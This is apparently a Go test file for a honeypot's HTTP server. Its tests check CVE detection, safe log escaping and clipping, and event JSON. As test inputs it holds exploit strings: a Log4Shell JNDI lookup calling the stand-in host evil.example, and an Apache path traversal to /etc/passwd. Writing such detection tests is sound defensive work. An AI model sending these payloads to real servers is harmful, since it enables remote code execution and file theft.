package httpserv

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/j-a-r-n-i-s/honeypot/internal/cvematch"
	"github.com/j-a-r-n-i-s/honeypot/internal/queue"
)

func TestCVEHitLog4ShellLogAndEvent(t *testing.T) {
	buf := captureLog(t)
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	req := httptest.NewRequest(http.MethodGet, "/", nil)
	req.Header.Set("User-Agent", "${jndi:ldap://evil.example/a}")
	req.RemoteAddr = "203.0.113.80:4400"
	s.handle(httptest.NewRecorder(), req)

	out := buf.String()
	cveLines := cveHitLines(out)
	if len(cveLines) != 1 {
		t.Fatalf("want exactly one http cve hit line, got %d in %q", len(cveLines), out)
	}
	line := cveLines[0]
	want := `http cve hit cve=CVE-2021-44228 rule=log4shell rev=1 kind=exploit confidence=high rules=1 ip=203.0.113.80 method="GET" path="/" query="" ua="${jndi:ldap://evil.example/a}"`
	if line != want {
		t.Fatalf("log line\n got %q\nwant %q", line, want)
	}
	t.Logf("example_cve_hit_line=%s", line)
	if cvematch.BaseRulesVersion() != "1" {
		t.Fatalf("example assumes rules=1, BaseRulesVersion=%q", cvematch.BaseRulesVersion())
	}

	hits, ok := got.Raw["cve_hits"].([]map[string]any)
	if !ok {
		// JSON round-trip shape when built as []map[string]any stays that type.
		if raw, ok2 := got.Raw["cve_hits"].([]any); ok2 {
			hits = make([]map[string]any, len(raw))
			for i, v := range raw {
				m, ok3 := v.(map[string]any)
				if !ok3 {
					t.Fatalf("cve_hits[%d] type %T", i, v)
				}
				hits[i] = m
			}
		} else {
			t.Fatalf("cve_hits type %T raw=%v", got.Raw["cve_hits"], got.Raw)
		}
	}
	if len(hits) != 1 {
		t.Fatalf("cve_hits len=%d want 1: %#v", len(hits), hits)
	}
	if hits[0]["rule"] != "log4shell" {
		t.Fatalf("rule=%v", hits[0]["rule"])
	}
	if rev, ok := hits[0]["rev"].(int); !ok || rev != 1 {
		t.Fatalf("rev=%v (%T) want 1", hits[0]["rev"], hits[0]["rev"])
	}
	if _, has := hits[0]["cve"]; has {
		t.Fatalf("sensor must not send cve in cve_hits: %#v", hits[0])
	}
	if _, has := hits[0]["confidence"]; has {
		t.Fatalf("sensor must not send confidence in cve_hits: %#v", hits[0])
	}
	if got.Raw["rules_version"] != cvematch.BaseRulesVersion() {
		t.Fatalf("rules_version=%v want %q", got.Raw["rules_version"], cvematch.BaseRulesVersion())
	}

	// Example line for artifacts / PR body (stable prefix).
	t.Logf("example_cve_hit_line=%s", strings.TrimSpace(line))
}

func TestCVEHitLogEscapesControlCharsAndClips(t *testing.T) {
	buf := captureLog(t)
	s := &Server{Report: func(queue.Event) {}}

	long := strings.Repeat("Z", cveLogClipPath+80)
	ua := "ua\n\r\x00\x1b" + strings.Repeat("U", cveLogClipUA+80)
	// httptest.NewRequest rejects a method that contains CTL. Assign Method
	// afterwards; net/http stores it as a plain string, so \n \r \x00 \x1b
	// are allowed on the value the handler logs.
	method := "M\n\r\x00\x1b" + strings.Repeat("M", cveLogClipMethod+40)

	req := httptest.NewRequest(http.MethodGet, "/x", nil)
	req.Method = method
	// ${jndi:...} is what makes log4shell hit; controls and the Z-run sit after it.
	req.URL.Path = "/${jndi:ldap://x/a}\n\r\x00\x1b" + long
	req.URL.RawQuery = "q=a\nb\rc\x00d\x1b" + long
	req.Header.Set("User-Agent", ua)
	req.RemoteAddr = "203.0.113.81:4401"
	s.handle(httptest.NewRecorder(), req)

	out := buf.String()
	cveLines := cveHitLines(out)
	if len(cveLines) < 1 {
		t.Fatalf("expected at least one cve hit line, log=%q", out)
	}
	for _, line := range cveLines {
		if strings.Contains(line, "\n") || strings.Contains(line, "\r") {
			t.Fatalf("cve hit line must be single-line (%%q): %q", line)
		}
		if strings.Contains(line, "\x00") || strings.Contains(line, "\x1b") {
			t.Fatalf("raw control bytes leaked into log: %q", line)
		}
		// %q form of newline / NUL / ESC
		if !strings.Contains(line, `\n`) && !strings.Contains(line, `\r`) &&
			!strings.Contains(line, `\x00`) && !strings.Contains(line, `\x1b`) {
			t.Fatalf("expected escaped controls in %%q fields: %q", line)
		}
		methodQ := quotedField(line, "method=")
		pathQ := quotedField(line, "path=")
		queryQ := quotedField(line, "query=")
		uaQ := quotedField(line, "ua=")
		if methodQ == "" || pathQ == "" || queryQ == "" || uaQ == "" {
			t.Fatalf("missing quoted fields: %q", line)
		}
		for _, q := range []string{methodQ, pathQ, queryQ, uaQ} {
			if !strings.Contains(q, `\n`) || !strings.Contains(q, `\r`) ||
				!strings.Contains(q, `\x00`) || !strings.Contains(q, `\x1b`) {
				t.Fatalf("field missing escaped controls: %q in %q", q, line)
			}
		}
		// Clip is on the raw value before %q.
		if strings.Count(pathQ, "Z") > cveLogClipPath {
			t.Fatalf("path not clipped to %d: %q", cveLogClipPath, pathQ)
		}
		if strings.Count(queryQ, "Z") > cveLogClipQuery {
			t.Fatalf("query not clipped to %d: %q", cveLogClipQuery, queryQ)
		}
		if strings.Count(uaQ, "U") > cveLogClipUA {
			t.Fatalf("ua not clipped to %d: %q", cveLogClipUA, uaQ)
		}
		if strings.Count(methodQ, "M") > cveLogClipMethod {
			t.Fatalf("method not clipped to %d: %q", cveLogClipMethod, methodQ)
		}
	}
}

func TestCVEHitLogOmitsBodyAndHeaders(t *testing.T) {
	buf := captureLog(t)
	s := &Server{Report: func(queue.Event) {}}
	const marker = "BODYMARKER-secret-XYZ"
	body := marker + " ${jndi:ldap://x/a}"
	req := httptest.NewRequest(http.MethodPost, "/api", strings.NewReader(body))
	req.Header.Set("Content-Type", "text/plain")
	req.Header.Set("Cookie", "secret=XYZ")
	req.Header.Set("Authorization", "Bearer super-secret-token")
	req.RemoteAddr = "203.0.113.83:4403"
	s.handle(httptest.NewRecorder(), req)
	out := buf.String()
	cveLines := cveHitLines(out)
	if len(cveLines) < 1 {
		t.Fatalf("expected a cve hit from the body payload, log=%q", out)
	}
	for _, line := range cveLines {
		if strings.Contains(line, marker) || strings.Contains(line, "secret=XYZ") ||
			strings.Contains(line, "super-secret-token") || strings.Contains(line, "Cookie") ||
			strings.Contains(line, "body=") || strings.Contains(line, "headers=") {
			t.Fatalf("body or header leaked into cve log: %q", line)
		}
	}
}

func TestCVEHitAbsentOnHarmlessRequest(t *testing.T) {
	buf := captureLog(t)
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	req := httptest.NewRequest(http.MethodGet, "/wp-login.php", nil)
	req.Header.Set("User-Agent", "zgrab/0.x")
	req.RemoteAddr = "203.0.113.50:5000"
	s.handle(httptest.NewRecorder(), req)

	out := buf.String()
	wantLog := `http hit 203.0.113.50 GET path="/wp-login.php" ua="zgrab/0.x"`
	if !strings.Contains(out, wantLog) {
		t.Fatalf("plain hit log changed: %q", out)
	}
	if len(cveHitLines(out)) != 0 {
		t.Fatalf("harmless request must not emit cve hit lines: %q", out)
	}
	if _, ok := got.Raw["cve_hits"]; ok {
		t.Fatalf("harmless raw must not have cve_hits: %#v", got.Raw)
	}
	if _, ok := got.Raw["rules_version"]; ok {
		t.Fatalf("harmless raw must not have rules_version: %#v", got.Raw)
	}
	// Byte-stable expected raw keys for this request (path/method/ua-driven).
	if got.Raw["path"] != "/wp-login.php" || got.Raw["method"] != "GET" {
		t.Fatalf("raw path/method drift: %#v", got.Raw)
	}
}

func TestCVEHitMultipleSortedLikeMatcher(t *testing.T) {
	buf := captureLog(t)
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	// apache-traversal-41773 (path) + log4shell (ua) → two hits, matcher sort.
	req := httptest.NewRequest(http.MethodGet, "/cgi-bin/.%2e/.%2e/etc/passwd", nil)
	req.Header.Set("User-Agent", "${jndi:ldap://evil.example/a}")
	req.RemoteAddr = "203.0.113.82:4402"
	s.handle(httptest.NewRecorder(), req)

	cveLines := cveHitLines(buf.String())
	if len(cveLines) != 2 {
		t.Fatalf("want 2 cve hit lines, got %d: %q", len(cveLines), buf.String())
	}

	wantIDs := matcherHitIDs(req, nil, false, "")
	if len(wantIDs) != 2 {
		t.Fatalf("matcher want 2 hits, got %v", wantIDs)
	}
	for i, id := range wantIDs {
		if !strings.Contains(cveLines[i], "rule="+id+" ") {
			t.Fatalf("line %d want rule=%s (matcher order %v): %q", i, id, wantIDs, cveLines[i])
		}
	}

	rawHits, ok := got.Raw["cve_hits"].([]map[string]any)
	if !ok {
		t.Fatalf("cve_hits type %T", got.Raw["cve_hits"])
	}
	if len(rawHits) != 2 {
		t.Fatalf("cve_hits=%#v", rawHits)
	}
	for i, id := range wantIDs {
		if rawHits[i]["rule"] != id {
			t.Fatalf("cve_hits order want %v got %#v", wantIDs, rawHits)
		}
	}
}

func TestCVEHitPHP2ShellProbeLogUnchangedPrefix(t *testing.T) {
	// Existing php2shell probe line must still appear; cve lines are additive.
	buf := captureLog(t)
	s := &Server{Report: func(queue.Event) {}}
	body, ct := multipartBody(t, map[string]string{php2shellField: "1"})
	req := httptest.NewRequest(http.MethodPost, "/index.php", body)
	req.Header.Set("Content-Type", ct)
	req.RemoteAddr = "203.0.113.53:4400"
	s.handle(httptest.NewRecorder(), req)
	out := buf.String()
	if !strings.Contains(out, `http php2shell probe 203.0.113.53 POST path="/index.php"`) {
		t.Fatalf("php2shell probe line missing: %q", out)
	}
}

func TestBaseRulesVersionFromPack(t *testing.T) {
	v := cvematch.BaseRulesVersion()
	if v == "" {
		t.Fatal("empty BaseRulesVersion")
	}
	// Must match embedded pack_version, not a second hard-coded literal in httpserv.
	if v != fmt.Sprintf("%d", cvematch.BasePack().PackVersion) {
		t.Fatalf("BaseRulesVersion=%q pack=%d", v, cvematch.BasePack().PackVersion)
	}
	var probe any = v
	if _, ok := probe.(string); !ok {
		t.Fatalf("rules_version must be string for portal text column, got %T", probe)
	}
}

func cveHitLines(logOut string) []string {
	var lines []string
	for _, line := range strings.Split(strings.TrimRight(logOut, "\n"), "\n") {
		// log.Printf prefix: "2009/01/23 01:23:23.123456 msg"
		if idx := strings.Index(line, "http cve hit "); idx >= 0 {
			lines = append(lines, line[idx:])
		}
	}
	return lines
}

// quotedField returns the Go %-quoted value after key (e.g. path=).
func quotedField(line, key string) string {
	i := strings.Index(line, key+`"`)
	if i < 0 {
		return ""
	}
	rest := line[i+len(key):]
	if !strings.HasPrefix(rest, `"`) {
		return ""
	}
	// Scan a Go double-quoted string.
	var b strings.Builder
	esc := false
	for _, r := range rest[1:] {
		if esc {
			b.WriteRune(r)
			esc = false
			continue
		}
		if r == '\\' {
			esc = true
			b.WriteRune(r)
			continue
		}
		if r == '"' {
			break
		}
		b.WriteRune(r)
	}
	return b.String()
}

func matcherHitIDs(r *http.Request, body []byte, attack bool, nodeKind string) []string {
	res := matchCVERules(r, body, attack, nodeKind)
	ids := make([]string, len(res.Hits))
	for i, h := range res.Hits {
		ids[i] = h.RuleID
	}
	return ids
}

// Ensure cve_hits JSON shape uses "rule"/"rev" only (portal P2-15 contract).
func TestCVEHitsJSONShape(t *testing.T) {
	raw := map[string]any{}
	attachCVEHits(raw, []cvematch.Hit{{RuleID: "log4shell", Rev: 1, CVE: []string{"CVE-2021-44228"}, Confidence: "high"}})
	b, err := json.Marshal(raw)
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !bytes.Contains(b, []byte(`"cve_hits":[{"rule":"log4shell","rev":1}]`)) &&
		!bytes.Contains(b, []byte(`"rule":"log4shell"`)) {
		t.Fatalf("unexpected json: %s", s)
	}
	if strings.Contains(s, "CVE-2021") || strings.Contains(s, "confidence") {
		t.Fatalf("cve/confidence leaked into event json: %s", s)
	}
	if !strings.Contains(s, `"rules_version":"`+cvematch.BaseRulesVersion()+`"`) {
		t.Fatalf("rules_version missing: %s", s)
	}
}
